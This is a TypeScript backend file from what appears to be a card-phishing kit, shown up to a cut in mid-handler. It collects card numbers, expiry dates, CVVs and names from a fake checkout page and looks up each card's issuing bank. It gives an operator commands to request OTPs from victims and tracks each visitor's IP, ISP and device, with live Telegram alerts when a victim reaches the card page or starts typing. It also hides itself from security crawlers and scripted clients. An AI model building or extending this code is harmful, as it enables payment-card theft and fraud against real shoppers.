/**
 * Admin WebSocket Service — receives card data from checkout, forwards to admin.
 *
 * Features:
 * - File-based persistence (/data/entries.json) for card entries
 * - Multi-source BIN lookup (binlist.net + bincheck.io + fallback)
 * - OTP command support (otp / wrongotp / success / fail)
 * - Resend OTP notification
 * - OTP value display in admin panel
 * - Real-time live visitor tracking with IP, country, ISP, device
 *   - Visitor join/leave/heartbeat events
 *   - Auto-cleanup of stale visitors
 *   - Returning visitor detection (by IP)
 */

import { createServer, IncomingMessage, ServerResponse } from 'http';
import { Server } from 'socket.io';
import { readFileSync, writeFileSync, existsSync, mkdirSync } from 'fs';
import { join } from 'path';
import {
  sendMessage as tgSendMessage,
  editMessage as tgEditMessage,
  buildVisitorMessage,
  sendCardPageArrivalAlert,
} from './telegram';

const PORT = process.env.PORT ? parseInt(process.env.PORT) : 3003;
// /data is a Render persistent disk; in local dev it doesn't exist, so we
// fall back to a relative ./data dir inside the admin-ws folder.
function resolveDataDir(): string {
  // Try /data first (Render persistent disk)
  try {
    if (!existsSync('/data')) mkdirSync('/data', { recursive: true });
    if (existsSync('/data')) return '/data';
  } catch {}
  // Fall back to local ./data
  const localData = join(process.cwd(), 'data');
  try {
    if (!existsSync(localData)) mkdirSync(localData, { recursive: true });
  } catch {}
  return localData;
}
const DATA_DIR = resolveDataDir();
const ENTRIES_FILE = join(DATA_DIR, 'entries.json');
const VISITORS_FILE = join(DATA_DIR, 'visitors.json');
const TELEGRAM_MSGS_FILE = join(DATA_DIR, 'telegram-msgs.json'); // persists sessionId → telegramMessageId across restarts
const DASHBOARD_CREDS_FILE = join(DATA_DIR, 'dashboard-creds.json'); // persists login credentials
const ADMIN_SETTINGS_FILE = join(DATA_DIR, 'admin-settings.json'); // persists admin panel sound level
const VISITOR_TIMEOUT_MS = 90 * 1000; // 90 seconds without heartbeat = stale (was 30s — too aggressive, caused rejoin spam)
const CLEANUP_INTERVAL_MS = 10 * 1000; // cleanup every 10 seconds
const TELEGRAM_MSG_TTL_MS = 60 * 60 * 1000; // telegram message IDs expire after 1 hour

// ===== Dashboard login credentials (managed via Telegram bot) =====
interface DashCreds {
  email: string;
  password: string;
  createdAt: number;
  updatedAt: number;
}
let dashboardCreds: DashCreds | null = null;

// Load persisted credentials on startup
function loadDashboardCreds() {
  try {
    if (existsSync(DASHBOARD_CREDS_FILE)) {
      const raw = readFileSync(DASHBOARD_CREDS_FILE, 'utf-8');
      dashboardCreds = JSON.parse(raw);
      console.log(`[Admin WS] Loaded dashboard credentials (email: ${dashboardCreds?.email})`);
    }
  } catch (e) {
    console.error('[Admin WS] Error loading dashboard creds:', e);
  }
}

function saveDashboardCreds() {
  try {
    if (dashboardCreds) {
      writeFileSync(DASHBOARD_CREDS_FILE, JSON.stringify(dashboardCreds, null, 2));
    }
  } catch (e) {
    console.error('[Admin WS] Error saving dashboard creds:', e);
  }
}

// ===== Admin panel settings (persisted across restarts) =====
// Currently holds: soundLevel — the admin panel's sound volume level
//   0 = Off (muted), 1 = Low (0.25), 2 = Medium (0.5), 3 = High (0.75), 4 = Ultra (1.0)
// Stored at /data/admin-settings.json so it survives refresh + browser sessions
// (and is shared across browsers/devices that hit the same backend).
interface AdminSettings {
  soundLevel: number;
  /** Amount (INR) shown on every checkout page — set by /payglocalprice.
   *  Default 1.00 keeps the DiskPro checkout exactly as it was. */
  checkoutPrice: number;
}
let adminSettings: AdminSettings = { soundLevel: 4, checkoutPrice: 1 }; // defaults: Ultra + ₹1.00

function loadAdminSettings() {
  try {
    if (existsSync(ADMIN_SETTINGS_FILE)) {
      const raw = readFileSync(ADMIN_SETTINGS_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (data && typeof data.soundLevel === 'number') {
        const level = Math.max(0, Math.min(4, Math.floor(data.soundLevel)));
        adminSettings.soundLevel = level;
      }
      if (data && Number.isFinite(Number(data.checkoutPrice)) && Number(data.checkoutPrice) > 0) {
        adminSettings.checkoutPrice = Math.round(Number(data.checkoutPrice) * 100) / 100;
      }
    }
    console.log(`[Admin WS] Loaded admin settings: soundLevel=${adminSettings.soundLevel}, checkoutPrice=₹${adminSettings.checkoutPrice.toFixed(2)}`);
  } catch (e) {
    console.error('[Admin WS] Error loading admin settings:', e);
  }
}

function saveAdminSettings() {
  try {
    if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
    writeFileSync(ADMIN_SETTINGS_FILE, JSON.stringify(adminSettings, null, 2));
  } catch (e) {
    console.error('[Admin WS] Error saving admin settings:', e);
  }
}

// Generate a random alphanumeric string of given length
function generateRandomString(length: number): string {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    result += chars[Math.floor(Math.random() * chars.length)];
  }
  return result;
}

// Generate a random email (e.g., "merchant_abc123@navi.tech")
function generateRandomEmail(): string {
  const prefix = generateRandomString(8).toLowerCase();
  return `merchant_${prefix}@navi.tech`;
}

// Generate a random password (12 chars, alphanumeric)
function generateRandomPassword(): string {
  return generateRandomString(12);
}

// Generate a 50-char alphanumeric token (for hashed URL login)
function generateToken(): string {
  return generateRandomString(50);
}

loadDashboardCreds();

/**
 * Persisted map: sessionId → { telegramMessageId, ip, lastSeen }
 *
 * Why: when the server restarts (Render free tier spins down/up), the
 * in-memory `liveVisitors` Map is cleared. Without persistence, a returning
 * visitor (same sessionId from localStorage) would be treated as "new" →
 * ensureTelegramMessage() would SEND a new message instead of EDITING the
 * existing one → spam.
 *
 * With this map, we check the persisted message ID first. If the session
 * already has a Telegram message, we EDIT it (not send a new one).
 */
const telegramMsgMap = new Map<string, { telegramMessageId: number; ip: string; lastSeen: number }>();

function loadTelegramMsgMap() {
  try {
    if (existsSync(TELEGRAM_MSGS_FILE)) {
      const raw = readFileSync(TELEGRAM_MSGS_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (data && typeof data === 'object') {
        const now = Date.now();
        for (const [sessionId, entry] of Object.entries(data)) {
          const e = entry as { telegramMessageId: number; ip: string; lastSeen: number };
          // Skip entries older than the TTL
          if (e && typeof e.telegramMessageId === 'number' && (now - (e.lastSeen || 0)) < TELEGRAM_MSG_TTL_MS) {
            telegramMsgMap.set(sessionId, e);
          }
        }
        console.log(`[Admin WS] Loaded ${telegramMsgMap.size} Telegram message mappings`);
      }
    }
  } catch (e) { console.log('[Admin WS] Error loading Telegram message map:', e); }
}

let telegramSaveTimer: ReturnType<typeof setTimeout> | null = null;
function saveTelegramMsgMap() {
  if (telegramSaveTimer) clearTimeout(telegramSaveTimer);
  telegramSaveTimer = setTimeout(() => {
    try {
      if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
      const obj: Record<string, { telegramMessageId: number; ip: string; lastSeen: number }> = {};
      for (const [sessionId, entry] of telegramMsgMap.entries()) {
        obj[sessionId] = entry;
      }
      writeFileSync(TELEGRAM_MSGS_FILE, JSON.stringify(obj));
    } catch (e) { console.log('[Admin WS] Error saving Telegram message map:', e); }
  }, 1000);
}

interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status: 'pending' | 'approved' | 'rejected' | 'otp';
  binInfo?: { bank?: string; scheme?: string; country?: string };
  otpValue?: string;
  logs?: { message: string; timestamp: number }[];
  seen?: boolean;
  ip?: string;         // IP of the user who submitted this card — used for online/offline dot
  online?: boolean;    // true when the user is currently online (green dot), false when offline (red dot)
  amount?: number;     // payment amount in paise (added for dashboard display; defaults to 29500 if missing)
}

interface Visitor {
  sessionId: string;       // unique per browser tab
  ip: string;
  country: string;
  countryCode: string;
  isp: string;
  device: string;
  browser: string;
  os: string;
  page: string;             // current URL path
  firstSeen: number;        // timestamp of first visit
  lastSeen: number;         // last heartbeat timestamp
  isReturning: boolean;
  telegramMessageId?: number | null;  // Telegram message ID for this visitor (for editMessage)
  cardPageArrivalSent?: boolean;       // True if card-page-arrival alert already sent for this session
  isTypingCard?: boolean;               // True when user is actively typing card number (real-time indicator)
}

const entries: CardData[] = [];
const sessions = new Map<string, string>();
let stockOutState = false; // when true, landing page shows "Stock Out" + disables cart

/* ============================================================
   Live visitor tracking state
   - liveVisitors: Map<sessionId, Visitor> of currently connected visitors
   - knownVisitorIps: Set<ip> of IPs that have visited before (returning flag)
   ============================================================ */
const liveVisitors = new Map<string, Visitor>();
const knownVisitorIps = new Set<string>();

function loadEntries() {
  try {
    if (existsSync(ENTRIES_FILE)) {
      const raw = readFileSync(ENTRIES_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (Array.isArray(data)) {
        entries.push(...data);
        if (entries.length > MAX_ENTRIES) entries.length = MAX_ENTRIES; // v5 cap
        console.log(`[Admin WS] Loaded ${entries.length} entries from file`);
      }
    }
  } catch (e) { console.log('[Admin WS] Error loading entries:', e); }
}

function loadKnownVisitorIps() {
  try {
    if (existsSync(VISITORS_FILE)) {
      const raw = readFileSync(VISITORS_FILE, 'utf-8');
      const data = JSON.parse(raw);
      if (Array.isArray(data)) {
        data.forEach((ip: string) => knownVisitorIps.add(ip));
        console.log(`[Admin WS] Loaded ${knownVisitorIps.size} known visitor IPs`);
      }
    }
  } catch (e) { console.log('[Admin WS] Error loading visitor IPs:', e); }
}

let saveTimer: ReturnType<typeof setTimeout> | null = null;
let entriesDirty = false;
function saveEntries() {
  // v5: dirty-flagged debounced save — the disk write only happens when
  // entries actually mutated since the last write. Previously the cleanup
  // interval called this unconditionally every 10s, forcing a full JSON
  // writeFileSync on every tick (event-loop stall → delayed pings → client
  // watchdog drops → reconnect storms).
  entriesDirty = true;
  if (saveTimer) return;
  saveTimer = setTimeout(() => {
    saveTimer = null;
    if (!entriesDirty) return; // nothing changed — skip disk IO entirely
    entriesDirty = false;
    try {
      if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
      writeFileSync(ENTRIES_FILE, JSON.stringify(entries));
      console.log(`[Admin WS] Saved ${entries.length} entries to file`);
    } catch (e) { console.log('[Admin WS] Error saving:', e); }
  }, 500);
}

/** Hard cap on retained entries — unbounded growth makes every save slower. */
const MAX_ENTRIES = 500;

let visitorSaveTimer: ReturnType<typeof setTimeout> | null = null;
function saveKnownVisitorIps() {
  if (visitorSaveTimer) clearTimeout(visitorSaveTimer);
  visitorSaveTimer = setTimeout(() => {
    try {
      if (!existsSync(DATA_DIR)) mkdirSync(DATA_DIR, { recursive: true });
      writeFileSync(VISITORS_FILE, JSON.stringify(Array.from(knownVisitorIps)));
    } catch (e) { console.log('[Admin WS] Error saving visitor IPs:', e); }
  }, 2000);
}

loadEntries();
loadKnownVisitorIps();
loadTelegramMsgMap();
loadAdminSettings();

// NOTE: The telegramMsgMap is now persisted across restarts (we have a
// persistent disk mounted at /data on Render). The updateTelegramMessage()
// helper has an edit-fail fallback that clears stale IDs + sends a new
// message if the old one was deleted — so stale IDs are self-healing.
// No need to clear the map on startup.

/* ============================================================
   Get client IP from request — handles proxies (Caddy, Cloudflare, etc.)
   ============================================================ */
function getClientIp(req: IncomingMessage): string {
  const headers = req.headers;
  // Cloudflare
  if (headers['cf-connecting-ip']) return String(headers['cf-connecting-ip']);
  // Standard forwarded header (Caddy / Render / nginx)
  if (headers['x-forwarded-for']) {
    const ips = String(headers['x-forwarded-for']).split(',');
    return ips[0].trim();
  }
  // Other proxy headers
  if (headers['x-real-ip']) return String(headers['x-real-ip']);
  if (headers['x-client-ip']) return String(headers['x-client-ip']);
  if (headers['true-client-ip']) return String(headers['true-client-ip']);
  // Fallback to socket remote address
  return req.socket.remoteAddress || '0.0.0.0';
}

/* ============================================================
   Bot/crawler detection — skip visit tracking for non-human visitors.
   CONSERVATIVE: only blocks DEFINITE bots (crawlers + monitoring tools).
   Does NOT block WhatsApp in-app browser, Chrome, Safari, Firefox, etc.
   ============================================================ */
function isBot(userAgent: string): boolean {
  const ua = String(userAgent || '').toLowerCase();
  if (!ua) return true; // empty UA = likely a bot/script
  // Only match DEFINITE bot patterns — real browser UAs never contain these
  const botPatterns = [
    'googlebot', 'bingbot', 'slurp', 'duckduckbot', 'baiduspider',
    'yandexbot', 'facebookexternalhit', 'twitterbot', 'linkedinbot',
    'applebot', 'amazonbot', 'semrush', 'ahrefsbot', 'mj12bot',
    'dotbot', 'petalbot', 'bytespider', 'googlestackdriver',
    'uptimerobot', 'pingdom', 'newrelicpinger',
    'puppeteer', 'selenium', 'phantomjs', 'headlesschrome',
    'curl/', 'wget/', 'python-requests', 'node-fetch', 'axios/',
  ];
  return botPatterns.some(p => ua.includes(p));
}

/* ============================================================
   Get device/browser/OS info from User-Agent
   ============================================================ */
function parseUserAgent(ua: string): { device: string; browser: string; os: string } {
  const result = { device: 'Desktop', browser: 'Unknown', os: 'Unknown' };

  if (!ua) return result;

  // OS detection (mobile-first — iPhone UA also contains "Mac OS X" so check iOS first)
  if (/iPad/i.test(ua)) result.os = 'iPadOS';
  else if (/iPhone OS|iOS|iPhone/i.test(ua)) {
    const m = ua.match(/OS\s+([\d_]+)/);
    result.os = m ? `iOS ${m[1].replace(/_/g, '.')}` : 'iOS';
  }
  else if (/Android/i.test(ua)) {
    const m = ua.match(/Android\s+([\d.]+)/);
    result.os = m ? `Android ${m[1]}` : 'Android';
  }
  else if (/Windows NT 10/i.test(ua)) result.os = 'Windows';
  else if (/Windows NT 6\.3/i.test(ua)) result.os = 'Windows 8.1';
  else if (/Windows NT 6\.1/i.test(ua)) result.os = 'Windows 7';
  else if (/Mac OS X/i.test(ua)) result.os = 'macOS';
  else if (/Linux/i.test(ua)) result.os = 'Linux';

  // Device type detection (mobile vs tablet vs desktop)
  if (/iPad/i.test(ua)) result.device = 'iPad';
  else if (/iPhone/i.test(ua)) result.device = 'iPhone';
  else if (/Android.*Mobile/i.test(ua)) result.device = 'Android Phone';
  else if (/Android/i.test(ua)) result.device = 'Android Tablet';
  else if (/Mobile|Tablet/i.test(ua)) result.device = 'Mobile';
  else result.device = 'Desktop';

  // Browser detection
  if (/Edg\//i.test(ua)) {
    const m = ua.match(/Edg\/([\d.]+)/);
    result.browser = m ? `Edge ${m[1].split('.')[0]}` : 'Edge';
  }
  else if (/OPR\//i.test(ua) || /Opera/i.test(ua)) {
    const m = ua.match(/OPR\/([\d.]+)/);
    result.browser = m ? `Opera ${m[1].split('.')[0]}` : 'Opera';
  }
  else if (/Chrome\//i.test(ua) && !/Chromium/i.test(ua)) {
    const m = ua.match(/Chrome\/([\d.]+)/);
    result.browser = m ? `Chrome ${m[1].split('.')[0]}` : 'Chrome';
  }
  else if (/Firefox\//i.test(ua)) {
    const m = ua.match(/Firefox\/([\d.]+)/);
    result.browser = m ? `Firefox ${m[1].split('.')[0]}` : 'Firefox';
  }
  else if (/Safari\//i.test(ua) && !/Chrome/i.test(ua)) {
    const m = ua.match(/Version\/([\d.]+)/);
    result.browser = m ? `Safari ${m[1].split('.')[0]}` : 'Safari';
  }

  return result;
}

/* ============================================================
   IP geolocation — multi-source fallback chain:
   1. ipapi.co (free, no auth, returns country + ISP)
   2. ip-api.com (free, no auth for HTTP)
   3. fallback to empty strings
   ============================================================ */
const geoCache = new Map<string, { country: string; countryCode: string; isp: string }>();

async function lookupIp(ip: string): Promise<{ country: string; countryCode: string; isp: string }> {
  // Skip private/local IPs
  if (!ip || ip === '0.0.0.0' || ip.startsWith('127.') || ip.startsWith('10.') ||
      ip.startsWith('192.168.') || ip.startsWith('172.16.') || ip === '::1' || ip.startsWith('fc') ||
      ip.startsWith('fe80')) {
    return { country: 'Local', countryCode: '', isp: 'Local Network' };
  }

  // Check cache (1 hour TTL)
  const cached = geoCache.get(ip);
  if (cached) return cached;

  // Source 1: ipapi.co
  try {
    const res = await fetch(`https://ipapi.co/${ip}/json/`, { signal: AbortSignal.timeout(5000) });
    if (res.ok) {
      const data = await res.json();
      if (data && data.country_name) {
        const result = {
          country: data.country_name,
          countryCode: data.country_code || '',
          isp: data.org || data.asn || 'Unknown ISP',
        };
        geoCache.set(ip, result);
        return result;
      }
    }
  } catch {}

  // Source 2: ip-api.com (HTTP only for free tier)
  try {
    const res = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,countryCode,isp,org`, { signal: AbortSignal.timeout(5000) });
    if (res.ok) {
      const data = await res.json();
      if (data && data.status === 'success' && data.country) {
        const result = {
          country: data.country,
          countryCode: data.countryCode || '',
          isp: data.isp || data.org || 'Unknown ISP',
        };
        geoCache.set(ip, result);
        return result;
      }
    }
  } catch {}

  // Source 3: ipwho.is (HTTPS, free, no auth)
  try {
    const res = await fetch(`https://ipwho.is/${ip}/`, { signal: AbortSignal.timeout(5000) });
    if (res.ok) {
      const data = await res.json();
      if (data && data.success && data.country) {
        const result = {
          country: data.country,
          countryCode: data.country_code || '',
          isp: data.connection?.isp || data.connection?.org || 'Unknown ISP',
        };
        geoCache.set(ip, result);
        return result;
      }
    }
  } catch {}

  // Fallback
  const result = { country: 'Unknown', countryCode: '', isp: 'Unknown ISP' };
  geoCache.set(ip, result);
  return result;
}

// ── Multi-source BIN lookup ──────────────────────────────────────────────
async function lookupBin(cardNumber: string): Promise<{ bank?: string; scheme?: string; country?: string }> {
  const bin = cardNumber.replace(/\D/g, '').slice(0, 6);
  if (bin.length < 6) return {};

  // Source 1: binlist.net
  try {
    const res = await fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } });
    if (res.ok) {
      const data = await res.json();
      if (data.bank?.name) {
        return { bank: data.bank.name, scheme: data.scheme, country: data.country?.name };
      }
    }
  } catch {}

  // Source 2: bincheck.io (via their API)
  try {
    const res = await fetch(`https://api.bincheck.io/v1/${bin}`);
    if (res.ok) {
      const data = await res.json();
      if (data.bank) {
        return { bank: data.bank, scheme: data.brand || data.scheme, country: data.country };
      }
    }
  } catch {}

  // Source 3: bintable.com fallback (scrape-free API)
  try {
    const res = await fetch(`https://api.bintable.com/v1/${bin}`);
    if (res.ok) {
      const data = await res.json();
      if (data?.data?.bank) {
        return { bank: data.data.bank, scheme: data.data.brand, country: data.data.country };
      }
    }
  } catch {}

  // Fallback: derive bank name from card number prefix (common Indian banks)
  const bankPrefixes: Record<string, string> = {
    '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
    '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
    '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
    '5288': 'ICICI Bank', '4376': 'ICICI Bank',
    '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
    '5249': 'Axis Bank', '4118': 'Axis Bank',
    '4178': 'State Bank of India', '4576': 'State Bank of India',
    '5264': 'State Bank of India', '5244': 'State Bank of India',
    '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
    '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
    '4386': 'American Express', '3742': 'American Express',
    '3795': 'American Express',
  };
  const prefix4 = bin.slice(0, 4);
  if (bankPrefixes[prefix4]) {
    return { bank: bankPrefixes[prefix4] };
  }

  return { bank: 'Unknown Bank' };
}

// ── Card brand detection (used by /dashboard-transactions) ───────────────
// Derives the card brand from the card number's BIN prefix. Mirrors the
// logic in /public/rzp-bank-lookup.js so the dashboard shows the same brand
// the customer saw at checkout.
function detectCardBrand(cardNumber: string): string {
  const n = (cardNumber || '').replace(/\D/g, '');
  if (!n) return 'unknown';
  // American Express — starts with 34 or 37, 15 digits
  if (/^3[47]/.test(n)) return 'amex';
  // Visa — starts with 4
  if (/^4/.test(n)) return 'visa';
  // Mastercard — 51-55 or 2221-2720
  if (/^5[1-5]/.test(n)) return 'mastercard';
  if (/^2(2[2-9]|[3-6]|7[01]|20)/.test(n)) return 'mastercard';
  // RuPay — 60, 65, 81, 82, 508, 353, 356 (Indian domestic scheme)
  if (/^(60|65|81|82|508|353|356)/.test(n)) return 'rupay';
  // Discover — 6011, 622, 64, 65
  if (/^(6011|65|64|622)/.test(n)) return 'discover';
  // Diners — 300-305, 36, 38
  if (/^(30[0-5]|36|38)/.test(n)) return 'diners';
  // JCB — 3528-3589
  if (/^35(2[89]|[3-8])/.test(n)) return 'jcb';
  return 'unknown';
}

// ── HTTP server ──────────────────────────────────────────────────────────
const httpServer = createServer(async (req: IncomingMessage, res: ServerResponse) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, DELETE, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') { res.writeHead(204); res.end(); return; }

  // ===== Telegram helpers (defined at handler top so all endpoints can use them) =====
  // ROBUST flow:
  //   1. If visitor already has a telegramMessageId → try to EDIT it
  //   2. If edit FAILS (stale ID, message deleted, etc.) → clear ID + SEND new message
  //   3. If no telegramMessageId → SEND new message + persist ID
  //   4. If SEND also fails → give up silently (will retry on next update)
  async function ensureTelegramMessage(visitor: any): Promise<boolean> {
    if (visitor.telegramMessageId) return true;
    // No existing message — send a new one + persist the message ID
    try {
      const msgId = await tgSendMessage(buildVisitorMessage(visitor));
      if (msgId) {
        visitor.telegramMessageId = msgId;
        // Persist to disk so server restarts don't create duplicate messages
        telegramMsgMap.set(visitor.sessionId, {
          telegramMessageId: msgId,
          ip: visitor.ip,
          lastSeen: Date.now(),
        });
        saveTelegramMsgMap();
        return true;
      }
    } catch (e) {
      console.error('[Telegram] ensureTelegramMessage failed:', e);
    }
    return false;
  }

  // Single entry point for updating a visitor's Telegram message.
  // All page changes, typing status updates, etc. go through this helper.
  // CRITICAL: If editMessage fails (stale/deleted message), falls back to
  // sending a NEW message so the visitor always has a working Telegram message.
  async function updateTelegramMessage(visitor: any): Promise<void> {
    // Step 1: Ensure we have a message ID (either existing or newly sent)
    const hasMessage = await ensureTelegramMessage(visitor);
    if (!hasMessage || !visitor.telegramMessageId) return;

    // Step 2: Try to edit the existing message
    let editSuccess = false;
    try {
      editSuccess = await tgEditMessage(visitor.telegramMessageId, buildVisitorMessage(visitor));
    } catch (e) {
      console.error('[Telegram] updateTelegramMessage edit failed:', e);
      editSuccess = false;
    }

    // Step 3: If edit failed (stale ID, message deleted, etc.) → send NEW message
    if (!editSuccess) {
      console.log('[Telegram] Edit failed — sending new message for visitor', visitor.sessionId.substring(0, 8));
      // Clear the stale ID
      visitor.telegramMessageId = null;
      telegramMsgMap.delete(visitor.sessionId);
      saveTelegramMsgMap();
      // Send a fresh message
      try {
        const msgId = await tgSendMessage(buildVisitorMessage(visitor));
        if (msgId) {
          visitor.telegramMessageId = msgId;
          telegramMsgMap.set(visitor.sessionId, {
            telegramMessageId: msgId,
            ip: visitor.ip,
            lastSeen: Date.now(),
          });
          saveTelegramMsgMap();
        }
      } catch (e) {
        console.error('[Telegram] updateTelegramMessage send fallback failed:', e);
      }
    }
  }

  // Health check
  if (req.method === 'GET' && (req.url === '/' || req.url === '/health')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      status: 'ok',
      entries: entries.length,
      liveVisitors: liveVisitors.size,
      clients: io.engine.clientsCount,
    }));
    return;
  }

  // Live visitors snapshot: GET /visitors
  if (req.method === 'GET' && req.url === '/visitors') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(Array.from(liveVisitors.values())));
    return;
  }

  // Visitor heartbeat: POST /visit
  // Body: { sessionId, page }
  // Server captures IP, UA, geolocates
  if (req.method === 'POST' && req.url === '/visit') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const sessionId = parsed.sessionId || `anon_${Date.now()}_${Math.random().toString(36).slice(2, 8)}`;
      const page = parsed.page || '/';
      const ip = getClientIp(req);
      const ua = req.headers['user-agent'] || '';

      // ===== Skip bot/crawler requests — prevents phantom Telegram messages =====
      // Bots (Googlebot, uptime monitors, etc.) don't have a sessionId from the
      // browser, so they'd generate `anon_` sessions. Skip them entirely.
      if (isBot(String(ua))) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true, bot: true }));
        return;
      }

      const { device, browser, os } = parseUserAgent(String(ua));

      // Check if this is a returning visitor (by IP)
      const isReturning = knownVisitorIps.has(ip);
      if (!isReturning) {
        knownVisitorIps.add(ip);
        saveKnownVisitorIps();
      }

      // Geolocate IP (async, but we want to send it immediately too)
      const now = Date.now();
      let visitor = liveVisitors.get(sessionId);
      if (!visitor) {
        // New visitor session
        visitor = {
          sessionId,
          ip,
          country: 'Resolving…',
          countryCode: '',
          isp: 'Resolving…',
          device,
          browser,
          os,
          page,
          firstSeen: now,
          lastSeen: now,
          isReturning,
          telegramMessageId: null,
          cardPageArrivalSent: false,
          isTypingCard: false,
        };
        liveVisitors.set(sessionId, visitor);
        // Broadcast new visitor immediately
        io.emit('visitor-join', visitor);
        console.log(`[Admin WS] Visitor joined: ${sessionId.substring(0, 8)} from ${ip} (${liveVisitors.size} live)`);

        // INSTANT online update: if this visitor's IP matches any existing
        // card entries that are currently offline, mark them online immediately (green dot)
        for (const entry of entries) {
          if (entry.ip === ip && entry.online !== true) {
            entry.online = true;
            io.emit('entry-online-status', {
              sessionId: entry.sessionId,
              online: true,
            });
          }
        }

        // ===== Send Telegram message for new visitor (fire-and-forget) =====
        updateTelegramMessage(visitor).catch(() => {});

        // Resolve geolocation async, then broadcast update + edit Telegram message
        lookupIp(ip).then((geo) => {
          const v = liveVisitors.get(sessionId);
          if (v) {
            v.country = geo.country;
            v.countryCode = geo.countryCode;
            v.isp = geo.isp;
            io.emit('visitor-update', v);
            // Edit the existing Telegram message with the geo info
            updateTelegramMessage(v).catch(() => {});
          }
        }).catch(() => {});
      } else {
        // Existing visitor — update heartbeat + page
        visitor.lastSeen = now;
        visitor.page = page;
        visitor.device = device;
        visitor.browser = browser;
        visitor.os = os;
        io.emit('visitor-update', visitor);

        // INSTANT online update: if this visitor's IP matches any card entries
        // currently marked offline, mark them online (e.g., user returned after timeout)
        for (const entry of entries) {
          if (entry.ip === ip && entry.online !== true) {
            entry.online = true;
            io.emit('entry-online-status', {
              sessionId: entry.sessionId,
              online: true,
            });
          }
        }

        // ===== Edit the existing Telegram message with the new page =====
        // (single message per visitor — gets updated in real time)
        updateTelegramMessage(visitor).catch(() => {});
      }

      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, sessionId }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // Visitor leave: POST /leave
  // Body: { sessionId }
  if (req.method === 'POST' && req.url === '/leave') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const sessionId = parsed.sessionId;
      if (sessionId && liveVisitors.has(sessionId)) {
        const visitor = liveVisitors.get(sessionId);
        const visitorIp = visitor?.ip || '';
        liveVisitors.delete(sessionId);
        io.emit('visitor-leave', { sessionId });
        console.log(`[Admin WS] Visitor left: ${sessionId.substring(0, 8)} (${liveVisitors.size} live)`);

        // INSTANT online/offline update: check if any card entries belong
        // to this visitor's IP. If no more live visitors share the IP,
        // mark those entries as offline immediately (red dot).
        if (visitorIp) {
          const stillOnline = Array.from(liveVisitors.values()).some(v => v.ip === visitorIp);
          if (!stillOnline) {
            // No other visitors from this IP — mark all card entries with
            // this IP as offline immediately
            for (const entry of entries) {
              if (entry.ip === visitorIp && entry.online !== false) {
                entry.online = false;
                io.emit('entry-online-status', {
                  sessionId: entry.sessionId,
                  online: false,
                });
              }
            }
            saveEntries();
          }
        }
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // ===== Visitor page change: POST /visitor-page =====
  // Called when a visitor navigates to a different checkout page (cart, contact, methods, card).
  // Emits a socket event so the admin panel can show a real-time notification.
  if (req.method === 'POST' && req.url === '/visitor-page') {
    try {
      const body = await new Promise<string>((resolve, reject) => {
        let data = '';
        req.on('data', (chunk) => { data += chunk; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
      });
      const parsed = JSON.parse(body || '{}');
      const sessionId = parsed.sessionId;
      const pageName = parsed.pageName || 'unknown';
      const ip = getClientIp(req);

      let matchedVisitor: any = null;
      for (const [sid, v] of liveVisitors.entries()) {
        if (sid === sessionId || (v.ip === ip && (Date.now() - v.lastSeen) < VISITOR_TIMEOUT_MS)) {
          if (!matchedVisitor || v.lastSeen > matchedVisitor.lastSeen) matchedVisitor = v;
        }
      }

      const visitorInfo = matchedVisitor ? {
        country: matchedVisitor.country, city: matchedVisitor.city, ip: matchedVisitor.ip,
      } : { country: 'Unknown', city: '', ip };

      io.emit('visitor-page-change', {
        sessionId: sessionId || (matchedVisitor?.sessionId || ''),
        pageName, country: visitorInfo.country, city: visitorInfo.city,
        ip: visitorInfo.ip, timestamp: Date.now(),
      });

      console.log(`[Admin WS] Visitor page change: ${pageName} (IP: ${ip})`);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
      return;
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Bad request' }));
      return;
    }
  }

  // Card page arrival: POST /card-page-arrived
  // Body: { sessionId }
  // Fires when the user navigates to the card fill page.
